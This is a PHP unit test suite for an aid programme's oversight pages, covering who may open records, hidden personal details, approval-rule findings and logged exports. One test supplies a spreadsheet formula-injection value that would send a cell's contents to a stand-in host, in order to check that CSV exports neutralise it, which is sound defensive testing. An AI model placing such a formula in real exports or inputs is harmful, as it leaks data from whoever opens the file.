<?php
declare(strict_types=1);

namespace Tests\Unit;

use AfricaGates\LoveExchange\Needs;
use AfricaGates\LoveExchange\Roles;
use AfricaGates\LoveExchange\Tables;
use DI\ContainerBuilder;
use Illuminate\Database\Capsule\Manager as DB;
use Psr\Http\Message\ResponseInterface;
use Slim\Factory\AppFactory;
use Slim\Psr7\Factory\ServerRequestFactory;
use Tests\TestCase;

/**
 * The Auditor's view and the dashboard, through the real router: who may open which page, that
 * the register shows nobody's details while one record shows them and records that it did, that
 * the duties findings catch a rule broken on a path the rules never saw, and that the log and its
 * exports name people and explain themselves.
 */
final class LexOversightTest extends TestCase
{
    protected function setUp(): void
    {
        parent::setUp();
        $_SESSION = [];
    }

    private function station(string $slug): int
    {
        return (int) DB::table(Tables::STATIONS)->where('slug', $slug)->value('id');
    }

    private function programme(): int
    {
        return (int) DB::table(Tables::PROGRAMMES)->value('id');
    }

    private function member(string $email, string $name = ''): int
    {
        return (int) DB::table('gates_users')->insertGetId(['name' => $name ?: 'Member ' . $email, 'email' => $email, 'password_hash' => 'x',
            'status' => 'active', 'email_verified' => 1, 'created_at' => date('Y-m-d H:i:s')]);
    }

    private function as(int $id): void
    {
        $_SESSION = ['user_id' => $id, 'acct_proof' => 'email'];
    }

    private function app(): \Slim\App
    {
        $b = new ContainerBuilder();
        $b->addDefinitions(dirname(__DIR__, 2) . '/config/container.php');
        AppFactory::setContainer($b->build());
        $app = AppFactory::create();
        (require dirname(__DIR__, 2) . '/src/routes.php')($app);
        $app->addRoutingMiddleware();
        $app->addErrorMiddleware(false, false, false);
        return $app;
    }

    private function get(string $path): ResponseInterface
    {
        $req = (new ServerRequestFactory())->createServerRequest('GET', $path);
        parse_str((string) parse_url($path, PHP_URL_QUERY), $q);
        return $this->app()->handle($req->withQueryParams($q));
    }

    private function post(string $path, array $body): ResponseInterface
    {
        return $this->app()->handle((new ServerRequestFactory())->createServerRequest('POST', $path)->withParsedBody($body));
    }

    /** A request at a station, asked by the person. @return object the row */
    private function asked(string $slug = 'ayobo', string $name = 'Adaeze Okafor', string $phone = '0803 123 4567'): object
    {
        $r = Needs::ask(['station_id' => $this->station($slug), 'item' => 'uniform', 'summary' => 'School uniform for a 9-year-old',
            'name' => $name, 'phone' => $phone, 'agree' => '1']);
        $this->assertTrue($r['ok']);
        return DB::table(Tables::NEEDS)->where('ref', $r['ref'])->first();
    }

    private function auditor(): int
    {
        $id = $this->member('auditor@example.org', 'Ifeoma Auditor');
        Roles::grant('auditor@example.org', Roles::AUDITOR, 'programme', $this->programme(), 'gates:admin:1');
        return $id;
    }

    // ── who may open what ───────────────────────────────────────────────────────────

    public function test_a_station_role_reads_its_dashboard_and_never_the_programmes_records(): void
    {
        $mgr = $this->member('mgr@ayobo.example');
        Roles::grant('mgr@ayobo.example', Roles::MANAGER, 'station', $this->station('ayobo'), 'gates:admin:1');
        $n = $this->asked('egbeda');
        $this->as($mgr);

        $d = $this->get('/stations/dashboard');
        $this->assertSame(200, $d->getStatusCode());
        $body = (string) $d->getBody();
        $this->assertStringContainsString('Ayobo', $body);
        $this->assertStringNotContainsString('Egbeda', $body, 'another station is not on their dashboard');
        $this->assertStringNotContainsString('/stations/records', $body, 'no link to a page they cannot open');

        foreach (['/stations/records', '/stations/records.csv', '/stations/events', '/stations/events.csv', '/stations/records/' . $n->lex_id] as $p) {
            $this->assertSame(404, $this->get($p)->getStatusCode(), $p);
        }
    }

    public function test_a_region_role_is_not_a_programme_reader(): void
    {
        $fin = $this->member('fin@example.org');
        Roles::grant('fin@example.org', Roles::FINANCE, 'region', (int) DB::table(Tables::REGIONS)->value('id'), 'gates:admin:1');
        $this->as($fin);
        $this->assertSame(200, $this->get('/stations/dashboard')->getStatusCode(), 'every station in the region on the dashboard');
        $this->assertSame(404, $this->get('/stations/records')->getStatusCode(), 'the register is for programme-wide readers');
    }

    public function test_only_the_director_sets_targets(): void
    {
        $mgr = $this->member('mgr@ayobo.example');
        Roles::grant('mgr@ayobo.example', Roles::MANAGER, 'station', $this->station('ayobo'), 'gates:admin:1');
        $this->as($mgr);
        $this->assertSame(404, $this->post('/stations/dashboard', ['needs' => '99'])->getStatusCode());
        $this->assertSame(20, \AfricaGates\LoveExchange\Metrics::targets()['needs']);

        $dir = $this->member('dir@example.org');
        Roles::grant('dir@example.org', Roles::DIRECTOR, 'programme', $this->programme(), 'gates:admin:1');
        $this->as($dir);
        $this->post('/stations/dashboard', ['needs' => '25']);
        $this->assertSame(25, \AfricaGates\LoveExchange\Metrics::targets()['needs']);
        $this->assertStringContainsString('Targets per station', (string) $this->get('/stations/dashboard')->getBody());
    }

    // ── the register and one record ─────────────────────────────────────────────────

    public function test_the_register_lists_references_and_no_personal_details(): void
    {
        $n = $this->asked('ayobo', 'Adaeze Okafor', '0803 123 4567');
        $this->asked('egbeda', 'Bisi Ade', '0805 222 3333');
        $this->as($this->auditor());
        $page = (string) $this->get('/stations/records')->getBody();
        $this->assertStringContainsString((string) $n->lex_id, $page);
        $this->assertStringContainsString('2 of 2', $page);
        foreach (['Adaeze', 'Okafor', '0803', 'Bisi'] as $private) $this->assertStringNotContainsString($private, $page, $private);
        // Minimised at the SOURCE, not only on the page: the rows the register and its export are
        // built from carry no personal field at all, so a template change cannot leak one.
        foreach (\AfricaGates\LoveExchange\Records::register([$this->station('ayobo'), $this->station('egbeda')], [])['rows'] as $row) {
            foreach (['name', 'phone', 'email', 'detail', 'owner_token_hash', 'ip_hash'] as $col) $this->assertObjectNotHasProperty($col, $row, $col);
        }

        $one = (string) $this->get('/stations/records?station=' . $this->station('egbeda'))->getBody();
        $this->assertStringContainsString('1 of 1', $one);
        $this->assertStringContainsString('station Egbeda', $one, 'the filters are said in words');
        $byRef = (string) $this->get('/stations/records?q=' . strtolower((string) $n->lex_id))->getBody();
        $this->assertStringContainsString('1 of 1', $byRef, 'a reference matches however it is cased');
    }

    public function test_opening_a_record_shows_the_person_and_records_that_it_did(): void
    {
        $n = $this->asked();
        $aud = $this->auditor();
        $this->as($aud);
        $page = (string) $this->get('/stations/records/' . $n->lex_id)->getBody();
        $this->assertStringContainsString('Adaeze Okafor', $page);
        $this->assertStringContainsString('Separation of duties', $page);
        $views = DB::table(Tables::EVENTS)->where('action', 'record.viewed')->where('ref', $n->lex_id)->get();
        $this->assertCount(1, $views);
        $this->assertSame('gates:user:' . $aud, $views[0]->actor);
        $this->assertStringContainsString('Ifeoma Auditor', $page, 'the opening is listed by name, including this one');

        $this->assertSame(404, $this->get('/stations/records/LEX-ND-2099-99999')->getStatusCode());
    }

    public function test_reading_the_log_is_not_logged(): void
    {
        $this->asked();
        $this->as($this->auditor());
        $before = DB::table(Tables::EVENTS)->count();
        $this->get('/stations/events');
        $this->get('/stations/records');
        $this->assertSame($before, DB::table(Tables::EVENTS)->count(), 'a log that records being read buries itself');
    }

    // ── the duties findings ─────────────────────────────────────────────────────────

    /** @return list<array{rule:string,state:string,detail:string}> */
    private function duties(object $n): array
    {
        return \AfricaGates\LoveExchange\Records::detail(DB::table(Tables::NEEDS . ' as n')->join(Tables::STATIONS . ' as s', 's.id', '=', 'n.station_id')
            ->where('n.id', $n->id)->first(['n.*', 's.name as station', 's.code as station_code']),
            new \AfricaGates\LoveExchange\Host\GatesIdentity(new \AfricaGates\Services\UserAccountService()))['duties'];
    }

    private function state(array $duties, string $starts): string
    {
        foreach ($duties as $d) if (str_starts_with($d['rule'], $starts)) return $d['state'];
        $this->fail("no finding for: $starts");
    }

    public function test_a_need_published_from_the_admin_console_is_found_outside_the_steps(): void
    {
        $n = $this->asked();
        Needs::check((int) $n->id, 7);   // the admin console publishes a small need in one press
        $d = $this->duties($n);
        $this->assertSame('broken', $this->state($d, 'Published only after'));
        $this->assertStringContainsString('admin console', implode(' ', array_column($d, 'detail')));
    }

    public function test_an_approval_by_someone_without_the_role_at_the_time_is_found(): void
    {
        $n = $this->asked();
        DB::table(Tables::NEEDS)->where('id', $n->id)->update(['status' => 'first_checked', 'category' => 'developmental', 'urgency' => 'urgent',
            'value_minor' => 500000, 'first_check_subject' => 'gates:user:999', 'first_check_at' => date('Y-m-d H:i:s')]);
        $asst = $this->member('asst@ayobo.example', 'Tola Assistant');
        // The role is granted AFTER the approval was written — a back-dated approval, or a row
        // written by hand. The screen could never have allowed it; the record shows it.
        DB::table(Tables::APPROVALS)->insert(['need_id' => $n->id, 'step' => 'assistant', 'actor' => 'gates:user:' . $asst, 'created_at' => '2026-01-01 09:00:00']);
        Roles::grant('asst@ayobo.example', Roles::ASSISTANT, 'station', $this->station('ayobo'), 'gates:admin:1');
        $d = $this->duties($n);
        $this->assertSame('broken', $this->state($d, 'Every approver held the role'));
        $this->assertStringContainsString('Tola Assistant', implode(' ', array_column($d, 'detail')), 'named, not numbered');
    }

    public function test_a_role_taken_away_later_still_counts_for_what_was_done_while_it_was_held(): void
    {
        $n = $this->asked();
        $asst = $this->member('asst@ayobo.example');
        Roles::grant('asst@ayobo.example', Roles::ASSISTANT, 'station', $this->station('ayobo'), 'gates:admin:1');
        DB::table(Tables::ROLES)->update(['granted_at' => '2026-01-01 08:00:00']);
        DB::table(Tables::APPROVALS)->insert(['need_id' => $n->id, 'step' => 'assistant', 'actor' => 'gates:user:' . $asst, 'created_at' => '2026-01-01 09:00:00']);
        Roles::revoke((int) DB::table(Tables::ROLES)->value('id'), 'gates:admin:1', 'Left the programme.');
        $this->assertSame('held', $this->state($this->duties($n), 'Every approver held the role'));
    }

    public function test_one_person_approving_two_steps_or_their_own_registration_is_found(): void
    {
        $n = $this->asked();
        DB::table(Tables::NEEDS)->where('id', $n->id)->update(['registered_by' => 'gates:user:5', 'value_minor' => 15000000]);
        DB::table(Tables::APPROVALS)->insert([
            ['need_id' => $n->id, 'step' => 'manager', 'actor' => 'gates:user:5', 'created_at' => date('Y-m-d H:i:s')],
            ['need_id' => $n->id, 'step' => 'director', 'actor' => 'gates:user:5', 'created_at' => date('Y-m-d H:i:s')],
        ]);
        $d = $this->duties($n);
        $this->assertSame('broken', $this->state($d, 'Approvers were not'));
        $detail = implode(' ', array_column($d, 'detail'));
        $this->assertStringContainsString('registered it and approved', $detail);
        $this->assertStringContainsString('approved 2 steps', $detail);
    }

    // ── the log and the exports ─────────────────────────────────────────────────────

    public function test_the_log_names_people_and_filters_from_what_it_holds(): void
    {
        $mgr = $this->member('mgr@ayobo.example', 'Chika Manager');
        Roles::grant('mgr@ayobo.example', Roles::MANAGER, 'station', $this->station('ayobo'), 'gates:admin:1');
        $n = $this->asked();
        Needs::decline((int) $n->id, 'Already met by a neighbour', 'gates:user:' . $mgr);
        $this->as($this->auditor());
        $page = (string) $this->get('/stations/events')->getBody();
        $this->assertStringContainsString('Chika Manager', $page);
        $this->assertStringNotContainsString('>gates:user:' . $mgr . '<', $page, 'never a bare subject where a name is known');
        $this->assertStringContainsString('<option value="need.declined"', $page, 'the action list is built from the log');
        $only = (string) $this->get('/stations/events?actor=' . rawurlencode('gates:user:' . $mgr))->getBody();
        $this->assertStringContainsString('1 of 1 events', $only);
    }

    public function test_an_export_explains_itself_neutralises_formulas_and_is_logged(): void
    {
        $mgr = $this->member('mgr@ayobo.example');
        $n = $this->asked();
        Needs::decline((int) $n->id, '=HYPERLINK("https://x.example/?"&A2,"click")', 'gates:user:' . $mgr);
        $aud = $this->auditor();
        $this->as($aud);

        $csv = (string) $this->get('/stations/events.csv?action=need.declined')->getBody();
        $lines = preg_split('/\r?\n/', trim($csv));
        $this->assertStringStartsWith('"Generated (UTC)"', $lines[0]);
        $this->assertStringContainsString('Ifeoma Auditor', $lines[1]);
        $this->assertStringContainsString('action need.declined', $lines[2], 'the source query, in words');
        $this->assertStringContainsString("'=HYPERLINK", $csv, 'a typed formula is text in the file');
        $this->assertStringNotContainsString(',=HYPERLINK', $csv);

        $rec = (string) $this->get('/stations/records.csv')->getBody();
        $this->assertStringContainsString((string) $n->lex_id, $rec);
        $this->assertStringNotContainsString('Adaeze', $rec, 'the register export carries no personal details');
        $this->assertSame(['export.events', 'export.records'], DB::table(Tables::EVENTS)->where('action', 'like', 'export.%')
            ->orderBy('id')->pluck('action')->all());
    }

    public function test_every_action_the_module_writes_has_words(): void
    {
        // Every quoted `area.verb` the module passes as an action: a record() call or Needs'
        // own self::event(). Swept from the source, so a new action without words fails here.
        $found = [];
        $it = new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator(dirname(__DIR__, 2) . '/src/LoveExchange', \FilesystemIterator::SKIP_DOTS));
        foreach ($it as $f) {
            if ($f->getExtension() !== 'php') continue;
            $php = (string) file_get_contents($f->getPathname());
            preg_match_all("/(?:Events::record\\([^;]*?|self::event\\([^;]*?)'((?:need|receiver|role|station|operations|launch|targets|export|record|report)\\.[a-z_]+)'/s", $php, $m);
            foreach ($m[1] as $a) $found[$a] = true;
        }
        $this->assertGreaterThan(15, count($found), 'the sweep found the actions it is meant to find');
        $this->assertSame([], array_values(array_diff(array_keys($found), array_keys(\AfricaGates\LoveExchange\Events::WORDS))));
    }
}
